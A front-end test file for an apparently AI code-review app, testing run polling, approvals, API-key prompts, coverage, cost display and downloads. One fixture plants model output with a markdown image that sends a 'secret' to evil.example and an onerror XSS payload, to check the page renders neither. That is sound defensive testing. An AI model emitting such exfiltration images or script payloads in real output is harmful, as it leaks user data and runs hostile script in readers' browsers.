import { cleanup, fireEvent, render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, beforeEach, expect, test, vi } from "vitest";
import type { Run, RunList, Step } from "./api";
import { App } from "./App";

const usage = { seconds: 0, tokens_in: 0, tokens_out: 0, cost: 0, cost_known: true };
const step: Step = { ...usage, name: "review", status: "done", detail: "", models: [], at: 0 };
const running: Run = {
  run_id: "r1", title: "review", code: "class A {}", project: null, steps: [], usage, status: "running", plan: [], plan_reason: "", agents_run: [], results: [],
  tests: null, debug: null, docs: null, pr_review: null, approval: null, error: null,
};
const waiting: Run = {
  ...running, status: "waiting_for_approval", plan: ["review", "test_gen"], agents_run: ["review"],
  results: ["review: ## Real bug\n![x](https://evil.example/?q=secret) <img src=x onerror=alert(1)>"],
  tests: {
    status: "test_failure", code: "class ATest {}", file_name: "ATest.java", failed: ["ATest.exactlyHundred"], attempts: 1,
    output: "[         4 tests successful      ]\n[         1 tests failed          ]",
    coverage: { lines: 4, lines_covered: 3, branches: 2, branches_covered: 1, never_ran: [7], half_tested: [] },
    first_coverage: null,
    set_aside: ["@Test void guess() {}"],
  },
  approval: { question: "Keep these tests?" },
};

// The fake server gives these answers in order, and keeps every request for the test to look at.
let answers: (Run | RunList | { status: number; detail: string } | "offline")[];
let requests: { method: string; path: string; key: string; body: any }[];

beforeEach(() => {
  answers = [];
  requests = [];
  localStorage.clear();
  sessionStorage.clear();
  location.hash = "";
  // Don't wait two real seconds between questions.
  const realTimeout = setTimeout;
  vi.stubGlobal("setTimeout", (action: () => void, ms?: number) => realTimeout(action, ms === 2000 ? 5 : ms));
  vi.stubGlobal("fetch", async (path: string, options: any) => {
    requests.push({
      method: options.method, path, key: options.headers["X-API-Key"], body: options.body && JSON.parse(options.body),
    });
    const answer = answers.shift();
    if (!answer) throw new Error(`Nobody expected ${options.method} ${path}`);
    if (answer === "offline") throw new TypeError("Failed to fetch");
    if ("detail" in answer) return new Response(JSON.stringify(answer), { status: answer.status });
    return new Response(JSON.stringify(answer), { status: options.method === "GET" ? 200 : 202 });
  });
});

afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
});

function openRunPage() {
  location.hash = "#/run/r1";
  render(<App />);
}

test("starts a run, asks until it stops, then stops asking", async () => {
  answers = [running, running, { ...running, plan: ["review", "test_gen"] }, waiting];
  location.hash = "#/new";
  render(<App />);
  await userEvent.click(screen.getByText("Fill in an example with a bug"));
  await userEvent.click(screen.getByRole("button", { name: "Start" }));

  await screen.findByText("Waiting for you");
  expect(requests[0]).toMatchObject({ method: "POST", path: "/runs" });
  expect(requests[0].body.code).toContain("class Discount");
  await new Promise((done) => setTimeout(done, 50));
  expect(requests).toHaveLength(4);
});

test("a rejection needs feedback, and the run goes on", async () => {
  answers = [waiting, running, { ...waiting, status: "finished", approval: null, agents_run: ["review", "test_gen"] }];
  openRunPage();
  const send = await screen.findByRole("button", { name: "Send answer" });
  expect(send).toHaveProperty("disabled", true); // nothing is chosen for the human
  await userEvent.click(screen.getByLabelText("Write them again"));
  await userEvent.click(send);
  expect(requests).toHaveLength(1); // the browser refuses to send the empty field
  await userEvent.type(screen.getByLabelText(/What should change/), "Test 100 too");
  await userEvent.click(send);
  await screen.findByText("Finished");
  expect(requests[1]).toMatchObject({ path: "/runs/r1/decision", body: { approved: false, feedback: "Test 100 too" } });
});

test("text from the model can't load anything", async () => {
  answers = [waiting];
  openRunPage();
  await userEvent.click(await screen.findByRole("button", { name: "Review" }));
  await screen.findByRole("heading", { name: "Real bug" });
  expect(document.querySelector("main img, main a")).toBeNull();
});

test("shows failed extra tests, and coverage only when the server measured it", async () => {
  answers = [waiting];
  openRunPage();
  await screen.findByText("3 of 4");
  screen.getByText("exactlyHundred");
  screen.getByText("@Test void guess() {}");
  cleanup();

  answers = [{ ...waiting, tests: { ...waiting.tests!, coverage: null } }];
  openRunPage();
  await screen.findByText("class ATest {}");
  expect(screen.queryByText("Lines that ran")).toBeNull();
});

test("shows an unproven fix as unproven", async () => {
  const debug = {
    status: "fix_failed", cause: "<b>notes</b> is never created", diff: "--- your code\n+++ fixed\n@@ -1 +1 @@\n-old line\n+new line",
    test_code: "class T {}", output: "", attempts: 3,
  };
  answers = [{ ...running, status: "finished", plan: ["debug"], agents_run: ["debug"], debug }];
  openRunPage();
  await screen.findByText("Not proven");
  screen.getByText(/Attempt 3 of 3/);
  screen.getByText("+new line");
  screen.getByText("<b>notes</b> is never created"); // as text, not as HTML
  expect(screen.queryByText("Fix proven")).toBeNull();
});

test("sends the error message, and shows the documentation", async () => {
  const docs = { name: "A", markdown: "## A\n\nHolds things.", code: "/** */ class A {}", missing: ["void b()"] };
  answers = [{ ...running, status: "finished", plan: ["docs"], agents_run: ["docs"], docs }];
  answers.push(answers[0]);
  location.hash = "#/new";
  render(<App />);
  await userEvent.click(screen.getByText("Fill in an example with a bug"));
  fireEvent.change(screen.getByLabelText(/Error message/), { target: { value: "NullPointerException" } });
  await userEvent.click(screen.getByRole("button", { name: "Start" }));
  await screen.findByText("Holds things.");
  screen.getByText(/Left out: 1/);
  expect(requests[0].body.error_log).toBe("NullPointerException");
});

test("sending the key starts one run, not two", async () => {
  answers = [{ status: 401, detail: "Send your key" }, running, waiting];
  location.hash = "#/new";
  render(<App />);
  await userEvent.click(screen.getByText("Fill in an example with a bug"));
  await userEvent.click(screen.getByRole("button", { name: "Start" }));
  await userEvent.type(await screen.findByLabelText(/needs its API key/), "k1");
  await userEvent.click(screen.getByRole("button", { name: "Use this key" }));
  await screen.findByText("Waiting for you");
  expect(requests.filter((request) => request.method === "POST")).toHaveLength(2); // the refused one and the real one
});

test("asks for the key when the server wants one", async () => {
  answers = [{ status: 401, detail: "Send your key" }, waiting];
  openRunPage();
  fireEvent.change(await screen.findByLabelText(/needs its API key/), { target: { value: "k1" } });
  await userEvent.click(screen.getByRole("button", { name: "Use this key" }));
  await screen.findByText("Waiting for you");
  expect(requests.map((request) => request.key)).toEqual(["", "k1"]);
});

test("keeps asking when the connection drops, but not when the run doesn't exist", async () => {
  answers = [running, "offline", waiting];
  openRunPage();
  await screen.findByText("Waiting for you");
  cleanup();

  requests = [];
  answers = [{ status: 404, detail: "No run with this id" }];
  openRunPage();
  await screen.findByText("No run with this id");
  await new Promise((done) => setTimeout(done, 50));
  expect(requests).toHaveLength(1);
});

test("shows a pull request review and where it was posted", async () => {
  const finding = { path: "A.java", line: 7, severity: "bug" as const, problem: "Wrong sign", fix: "Use >=" };
  answers = [{
    ...running, status: "finished", plan: ["pr_review"], agents_run: ["pr_review"],
    results: ["pr_review: as text", "pr_review: posted at https://github.com/o/r/pull/1#r1"],
    pr_review: { summary: "1 bugs", warnings: ["Read line 3 yourself."], skipped: [], comments: [], elsewhere: [finding] },
  }];
  openRunPage();
  await screen.findByText("Wrong sign");
  screen.getByText("Read line 3 yourself.");
  const link = screen.getByRole("link", { name: /Open the posted review/ });
  expect(link.getAttribute("href")).toBe("https://github.com/o/r/pull/1#r1");
});

test("the dashboard shows the runs of the server and what they cost", async () => {
  const list: RunList = {
    runs: [{ ...usage, run_id: "r1", kind: "code", title: "check my discount", status: "finished", test_status: "code_error", created_at: "2026-12-23T09:00:00Z", seconds: 31, tokens_in: 4000, tokens_out: 500, cost: 0.0065 }],
    totals: { runs: 2, cost: 0.02, cost_known: true, by_step: [{ name: "write_tests", times: 2, tokens_in: 1, tokens_out: 1, cost: 0.02, cost_known: true }] },
  };
  answers = [list];
  render(<App />);
  const link = await screen.findByRole("link", { name: "check my discount" });
  expect(link.getAttribute("href")).toBe("#/run/r1");
  screen.getByText("Finished, no tests ran");
  screen.getByText("$0.0065");
  screen.getByText("$0.0100"); // the average
  screen.getByText("Write tests");
  await new Promise((done) => setTimeout(done, 50));
  expect(requests).toHaveLength(1); // nothing is running, so there is nothing to ask again
});

test("the timeline shows time and cost, and says when a price is missing", async () => {
  answers = [{
    ...waiting,
    steps: [
      { ...step, name: "supervisor", seconds: 0.01 }, // only plain code between two agents
      { ...step, seconds: 8, tokens_in: 900, tokens_out: 100, cost: 0.0014, models: ["global.anthropic.claude-haiku-4-5-20251001-v1:0"] },
      { ...step, name: "write_tests", status: "failed", seconds: 2, tokens_in: 5, tokens_out: 5, cost_known: false, models: ["new-model"] },
      { ...step, name: "approval", status: "waiting", seconds: 99 },
    ],
    usage: { ...usage, seconds: 10, cost: 0.0014, cost_known: false },
  }];
  openRunPage();
  await screen.findByText("claude-haiku-4-5");
  screen.getByText("$0.0014");
  screen.getByText("no price");
  screen.getByText(/over \$0.0014/);
  expect(screen.queryByText("Pick the agents")).toBeNull();
});

test("downloads the tests under the name Java wants", async () => {
  let file: Blob | undefined, name = "";
  URL.createObjectURL = (blob) => { file = blob as Blob; return "blob:x"; };
  URL.revokeObjectURL = () => {};
  const click = vi.spyOn(HTMLAnchorElement.prototype, "click").mockImplementation(function (this: HTMLAnchorElement) { name = this.download; });
  answers = [waiting];
  openRunPage();
  await userEvent.click(await screen.findByRole("button", { name: "Download the tests" }));
  click.mockRestore();
  expect(name).toBe("ATest.java");
  expect(file!.size).toBe("class ATest {}".length);
});

test("says how to give DevPilot a class that the code needs", async () => {
  const output = "/src/main/Packing.java:5: error: cannot find symbol\n  symbol:   class Warehouse\n  location: class Packing\n"
    + "/src/main/Packing.java:7: error: cannot find symbol\n  symbol:   class Warehouse\n";
  answers = [{ ...waiting, status: "finished", approval: null, agents_run: ["review", "test_gen"], tests: { ...waiting.tests!, status: "code_error", output, coverage: null } }];
  openRunPage();
  await screen.findByText("Finished, no tests ran");
  screen.getByText("Warehouse"); // once, not twice
  await userEvent.click(screen.getByRole("link", { name: "index the project" }));
  await screen.findByLabelText("Project name");
});
